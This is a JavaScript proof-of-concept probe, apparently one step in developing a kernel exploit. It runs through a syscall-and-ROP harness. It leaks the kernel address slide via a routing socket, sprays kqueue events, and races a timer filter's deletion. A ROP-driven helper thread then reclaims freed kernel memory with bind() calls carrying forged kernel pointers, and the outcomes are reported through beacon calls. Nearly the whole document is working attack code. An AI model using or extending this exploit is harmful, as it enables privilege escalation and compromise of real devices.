// probe548 — DECISIVE EVFILT test: >fire-bound settle + 2-kqueue hold.
//
// probe544..547 all missed. probe547 proved the helper really executed its
// arm/delete/bind x200 chain (it consumed the release byte and wrote its
// signal), so "helper didn't run" and "32 binds too few" are ruled out. The
// remaining split is:
//   (a) the -15 callout had not fired before EV_DELETE, so the delete cancelled
//       the timer and no stale task ever existed; probe532 only bounds the fire
//       latency to <=3 ms, and our settles were 0.2/0.5/1.5/2 ms;
//   (b) the freed hook is not handed to the bind allocation / the task does
//       not survive.
//
// This probe removes (a): settle 3.5 ms (> the <=3 ms bound from probe532), and
// a longer hold so the delete+spray still fit. The -12 walk is global across
// kqueues (probe530's tail sentinel timing spans kqP/kqT), so two 16 KiB bulk
// kqueues give ~2x the walk (~7.2 ms) while staying inside the per-kqueue wire
// limit.
//
// Helper (same as probe547): read(svR) -> arm 48 -> settle 3.5ms -> delete 48
//   -> bind(120) x200 -> write 0x37 to svW -> park.
// Main: zero P, zero P2 -> headBlock -> release helper -> sleep 25ms
//   -> recvfrom(svR) signal -> poll(0x401).
//
// sb: 0x37 helper completed, 0x42 release never consumed (didn't run),
//     0x00 helper faulted before the signal. post -1/22 = WRITE.
const SYS = {
  mmap: 477, open: 5, read: 3, write: 4, socketpair: 135, socket: 97,
  setsockopt: 105, recvfrom: 29, nanosleep: 240, kqueue: 362, kevent: 363,
  poll: 209, bind: 104, close: 6,
};
const N12 = 0x4000;             // 16384 idents per bulk kqueue (~16 KiB each)
const CHUNK = 128;
const NCHUNK = N12 / CHUNK;     // 128 rounds, 2 calls each -> 32768 nodes total
const KV = 48;
const NB = 200;
const SA_LEN = 120;
const BIG = 0x401;
const LOW = [0x10000000, 0x20000000];
const MAP_FIXED_EXCL = 0x5012;
const F12 = 0x0001fff4;
const F15V = 0x0019fff1;
const F15D = 0x0002fff1;
const THUNK0 = 0xffffffff80472868n;
const MAXF0 = 0xffffffff83b60428n;
const SCG = 0xffffffff83b5c310n, RET180 = 0xffffffff80d08650n;

let headCh = 0, bulkP = 0, bulkP2 = 0, vicCh = 0, delCh = 0, rtmMsg = 0, opt = 0;
let sleep50 = 0, pfds = 0, sa = 0, ff = 0, sv = 0, ev = 0, gobuf = 0, sigbuf = 0, sigwr = 0;
let zv = 0, np = 0, ts = 0, tsPast = 0, settleH = 0, sleep25 = 0, sleep200 = 0, parkTs = 0;
let P = -1, P2 = -1, zeroFd = -1, svR = -1, svW = -1, rtmFd = -1, bsockh = -1;
let kqS = -1, kqP = -1, kqP2 = -1, kqVh = -1;
let slide = 0n, leakOk = 0, param = 0;
let basePoll = -2, baseEr = -1, thr = -2;
let zeroRet = -2, zero2 = -2, blk = -2, rel = -2, afterHold = -2, sig = -2, sb = -1, postPoll = -2, postEr = -1;
let late1 = -2, late1e = -1, late2 = -2, late2e = -1;

function fill12(base, count, ident0) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, F12); write32(b + 0xc, 1);
    write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
}
function fillVic() {
  for (let i = 0; i < KV; i++) {
    const b = vicCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15V); write32(b + 0xc, 0);
    write64(b + 0x10, BigInt(tsPast)); write64(b + 0x18, 0n);
  }
}
function fillDel() {
  for (let i = 0; i < KV; i++) {
    const b = delCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15D); write32(b + 0xc, 0);
    write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
}
function buildPfds() {
  for (let i = 0; i < BIG; i++) { write32(pfds + i * 8, 0xffffffff); write32(pfds + i * 8 + 4, 0); }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(rtmMsg + i, 0);
  write16(rtmMsg + 0, 0x1f0); write8(rtmMsg + 2, 5); write8(rtmMsg + 3, 4);
  write32(rtmMsg + 12, 0x41); write32(rtmMsg + 20, 0x1234);
  write8(rtmMsg + 0x98, 0x58); write8(rtmMsg + 0x99, 2);
  write32(rtmMsg + 0x9c, 0x0100007f);
  write8(rtmMsg + 0xf0, 0xff); write8(rtmMsg + 0xf1, 28);
}
function buildSa() {
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write64(sa + 0x48, 0n);
  write16(sa + 0x50, 0x100);
  write64(sa + 0x58, THUNK0 + slide);
  write64(sa + 0x60, MAXF0 + slide);
}
function makeThread(t, stSize, body) {
  const st = malloc(stSize);
  const p = malloc(0x68);
  const tl = malloc(0x40), ct = malloc(8), pt = malloc(8);
  const hH = st + 0x400;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  body(hb, hH);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(p + 0x00, t.pop_rax);
  write64(p + 0x10, st);
  write64(p + 0x18, 0x400);
  write64(p + 0x20, tl);
  write64(p + 0x30, ct);
  write64(p + 0x38, pt);
  return p;
}
function poc_prepare() {
  headCh = malloc(0x20);
  bulkP = malloc(CHUNK * 0x20);
  bulkP2 = malloc(CHUNK * 0x20);
  vicCh = malloc(KV * 0x20);
  delCh = malloc(KV * 0x20);
  rtmMsg = malloc(0x1400);
  opt = malloc(16); write32(opt, 5);
  sleep50 = malloc(16); write64(sleep50, 0n); write64(sleep50 + 8, 50000000n);
  pfds = malloc(BIG * 8);
  sa = malloc(SA_LEN);
  ff = malloc(0x1000);
  sv = malloc(8); ev = malloc(0x40);
  gobuf = malloc(8); write8(gobuf, 0x42);
  sigbuf = malloc(8); write8(sigbuf, 0x00);
  sigwr = malloc(8); write8(sigwr, 0x37);
  ts = malloc(16); write64(ts, 2n); write64(ts + 8, 0n);
  tsPast = malloc(16); write64(tsPast, 0xffffffffffffffffn); write64(tsPast + 8, 0n);
  settleH = malloc(16); write64(settleH, 0n); write64(settleH + 8, 3500000n);   // 3.5 ms (>3 ms fire bound)
  sleep25 = malloc(16); write64(sleep25, 0n); write64(sleep25 + 8, 25000000n);
  sleep200 = malloc(16); write64(sleep200, 0n); write64(sleep200 + 8, 200000000n);
  parkTs = malloc(16); write64(parkTs, 100n); write64(parkTs + 8, 0n);
  for (let i = 0; i < 0x1000; i++) write8(ff + i, 0xff);
  const z = '/dev/zero'; zv = malloc(z.length + 1);
  for (let i = 0; i < z.length; i++) write8(zv + i, z.charCodeAt(i));
  write8(zv + z.length, 0);
  const n = '/dev/null'; np = malloc(n.length + 1);
  for (let i = 0; i < n.length; i++) write8(np + i, n.charCodeAt(i));
  write8(np + n.length, 0);
  globalThis.POC_ROUNDS = NCHUNK + 4;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const call = (rax, args, tag) => ({ rax, address: t.syscall_wrapper, args, tag });
  if (R === 0) return [
    call(SYS.mmap, [LOW[0], 0x10000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP0'),
    call(SYS.mmap, [LOW[1], 0x10000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP1'),
    call(SYS.open, [np, 0, 0], 'null'),
    call(SYS.open, [zv, 0, 0], 'zero'),
    call(SYS.socketpair, [1, 1, 0, sv], 'sp'),
    call(SYS.kqueue, [], 'kqS'),
    call(SYS.kqueue, [], 'kqP'),
    call(SYS.kqueue, [], 'kqP2'),
    call(SYS.kqueue, [], 'kqVh'),
    call(SYS.socket, [17, 3, 0], 'rtm'),
    call(SYS.socket, [2, 2, 0], 'bsock'),
    ER,
  ];
  if (R === 1) {
    if (P < 0 || P2 < 0) return [ER];
    writeRtmMsg();
    fill12(headCh, 1, P);
    fill12(bulkP, CHUNK, P);
    fill12(bulkP2, CHUNK, P2);
    buildPfds();
    const calls = [
      call(SYS.setsockopt, [rtmFd, 0xffff, 0x20, opt, 16], 'rtmsopt'),
      call(SYS.write, [rtmFd, rtmMsg, 0x1f0], 'rtmwrite'),
      ER,
      call(SYS.nanosleep, [sleep50, 0], 'rtmsleep'),
      call(SYS.recvfrom, [rtmFd, rtmMsg + 0x400, 0x1000, 0x80, 0, 0], 'rtmrecv'),
      ER,
      call(SYS.close, [rtmFd], 'rtmclose'),
    ];
    for (let i = 0; i < 4; i++) {
      calls.push(call(SYS.write, [svW, ff, 0x1000], 'fillW' + i));
      calls.push(call(SYS.read, [svR, P + 0x1000 * i, 0x1000], 'fillR' + i));
    }
    for (let i = 0; i < 4; i++) {
      calls.push(call(SYS.write, [svW, ff, 0x1000], 'fillW2_' + i));
      calls.push(call(SYS.read, [svR, P2 + 0x1000 * i, 0x1000], 'fillR2_' + i));
    }
    calls.push(call(SYS.kevent, [kqS, headCh, 1, 0, 0, 0], 'armHead'));
    calls.push(call(SYS.kevent, [kqP, bulkP, CHUNK, 0, 0, 0], 'armP0'));
    calls.push(call(SYS.kevent, [kqP2, bulkP2, CHUNK, 0, 0, 0], 'armP2_0'));
    calls.push(call(SYS.poll, [pfds, BIG, 0], 'basePoll'));
    calls.push(ER);
    return calls;
  }
  if (R === 2) {
    buildSa(); fillVic(); fillDel();
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (!param) {
      param = makeThread(t, 0x7000, (hb, hH) => {
        const p3 = (rax, a, b, c) => {
          hb.push(t.pop_rax); hb.push(rax);
          hb.push(t.pop_rdi); hb.push(a);
          hb.push(t.pop_rsi); hb.push(b);
          hb.push(t.pop_rdx); hb.push(c);
          hb.push(t.syscall_wrapper);
        };
        const p6 = (rax, a, b, c, d, e, f) => {
          hb.push(t.pop_rax); hb.push(rax);
          hb.push(t.pop_rdi); hb.push(a);
          hb.push(t.pop_rsi); hb.push(b);
          hb.push(t.pop_rdx); hb.push(c);
          hb.push(t.pop_rcx); hb.push(d);
          hb.push(t.pop_r8); hb.push(e);
          hb.push(t.pop_r9); hb.push(f);
          hb.push(t.syscall_wrapper);
        };
        const p2 = (rax, a, b) => {
          hb.push(t.pop_rax); hb.push(rax);
          hb.push(t.pop_rdi); hb.push(a);
          hb.push(t.pop_rsi); hb.push(b);
          hb.push(t.syscall_wrapper);
        };
        p3(SYS.read, svR, gobuf, 1);
        p6(SYS.kevent, kqVh, vicCh, KV, 0, 0, 0);
        p2(SYS.nanosleep, settleH, 0);                 // 3.5 ms
        p6(SYS.kevent, kqVh, delCh, KV, 0, 0, 0);
        for (let i = 0; i < NB; i++) p3(SYS.bind, bsockh, sa, SA_LEN);
        p3(SYS.write, svW, sigwr, 1);
        const loop = hb.length;
        p2(SYS.nanosleep, parkTs, 0);
        hb.push(t.pop_rsp); hb.push(hH + loop * 8);
      });
    }
    fill12(bulkP, CHUNK, P + 1 * CHUNK);
    fill12(bulkP2, CHUNK, P2 + 1 * CHUNK);
    return [
      { address: thrNew, args: [param, 0x68], tag: 'helper' },
      call(SYS.kevent, [kqP, bulkP, CHUNK, 0, 0, 0], 'armP1'),
      call(SYS.kevent, [kqP2, bulkP2, CHUNK, 0, 0, 0], 'armP2_1'),
      ER,
    ];
  }
  if (R >= 3 && R <= NCHUNK) {
    const c = R - 1;
    fill12(bulkP, CHUNK, P + c * CHUNK);
    fill12(bulkP2, CHUNK, P2 + c * CHUNK);
    return [
      call(SYS.kevent, [kqP, bulkP, CHUNK, 0, 0, 0], 'armP' + c),
      call(SYS.kevent, [kqP2, bulkP2, CHUNK, 0, 0, 0], 'armP2_' + c),
      ER,
    ];
  }
  if (R === NCHUNK + 1) {
    if (!leakOk) return [ER];
    return [
      call(SYS.read, [zeroFd, P, N12], 'zeroPage'),
      call(SYS.read, [zeroFd, P2, N12], 'zeroPage2'),
      call(SYS.kevent, [kqS, 0, 0, ev, 1, ts], 'headBlock'),
      call(SYS.write, [svW, gobuf, 1], 'release'),
      call(SYS.nanosleep, [sleep25, 0], 'afterHold'),
      call(SYS.recvfrom, [svR, sigbuf, 1, 0x80, 0, 0], 'sig'),
      call(SYS.poll, [pfds, BIG, 0], 'postPoll'),
      ER,
    ];
  }
  if (R === NCHUNK + 2) return [
    call(SYS.nanosleep, [sleep200, 0], 'sleep200'),
    call(SYS.poll, [pfds, BIG, 0], 'late1'),
    ER,
  ];
  return [call(SYS.poll, [pfds, BIG, 0], 'late2'), ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => {
    try {
      const x = BigInt.asUintN(64, p);
      if (x < 0x800000000n || x >= 0x900000000n) return -1;
      return read_uint32(read_memory(Number(x), 4, 'e'), 0);
    } catch (e) { return -1; }
  };
  const u32 = (a) => { try { return read_uint32(read_memory(a, 4, 'r'), 0); } catch (e) { return -1; } };
  if (R === 0) {
    P = num(v[1]) === LOW[0] ? LOW[0] : -1;
    P2 = num(v[2]) === LOW[1] ? LOW[1] : -1;
    zeroFd = num(v[4]);
    svR = u32(sv); svW = u32(sv + 4);
    kqS = num(v[6]); kqP = num(v[7]); kqP2 = num(v[8]); kqVh = num(v[9]); rtmFd = num(v[10]); bsockh = num(v[11]);
    beacon('P548R', `P=${P}|P2=${P2}|zero=${zeroFd}|sp=${svR},${svW}|kq=${kqS},${kqP},${kqP2},${kqVh}|rtm=${rtmFd}|bsock=${bsockh}`);
    return false;
  }
  if (R === 1) {
    const recv = num(v[5]);
    try {
      const a = BigInt.asUintN(64, read64(rtmMsg + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(rtmMsg + 0x400 + 0x180));
      const s1 = a - SCG, s2 = b - RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { slide = s1; leakOk = 1; }
    } catch (e) {}
    const L = v.length;
    basePoll = num(v[L - 2]); baseEr = errnoAt(v[L - 1]);
    beacon('P548L', `recv=${recv}|slide=0x${slide.toString(16)}|ok=${leakOk}|base=${basePoll}/${baseEr}|n=${L}`);
    return false;
  }
  if (R === 2) { thr = num(v[1]); beacon('P548T', `helper=${thr}|NB=${NB}|slide=0x${slide.toString(16)}`); return false; }
  if (R >= 3 && R <= NCHUNK - 1) return false;
  if (R === NCHUNK) { beacon('P548B', `armLast=${num(v[2])}|chunks=${NCHUNK}|slide=0x${slide.toString(16)}`); return false; }
  if (R === NCHUNK + 1) {
    if (!leakOk) { beacon('P548NO', `leak=${leakOk}`); return false; }
    zeroRet = num(v[1]); zero2 = num(v[2]); blk = num(v[3]); rel = num(v[4]); afterHold = num(v[5]); sig = num(v[6]); postPoll = num(v[7]); postEr = errnoAt(v[8]);
    try { sb = read_memory(sigbuf, 1, 'b')[0]; } catch (e) { sb = -1; }
    beacon('P548A', `zero=${zeroRet},${zero2}|blk=${blk}|rel=${rel}|sig=${sig}|sb=0x${(sb>>>0).toString(16)}|post=${postPoll}/${postEr}|slide=0x${slide.toString(16)}`);
    return false;
  }
  if (R === NCHUNK + 2) { late1 = num(v[2]); late1e = errnoAt(v[3]); beacon('P548P1', `late1=${late1}/${late1e}`); return false; }
  late2 = num(v[1]); late2e = errnoAt(v[2]);
  beacon('P548', `base=0/0|post=${postPoll}/${postEr}|late1=${late1}/${late1e}|late2=${late2}/${late2e}|slide=0x${slide.toString(16)}`);
  return false;
}
function poc_finish() {}
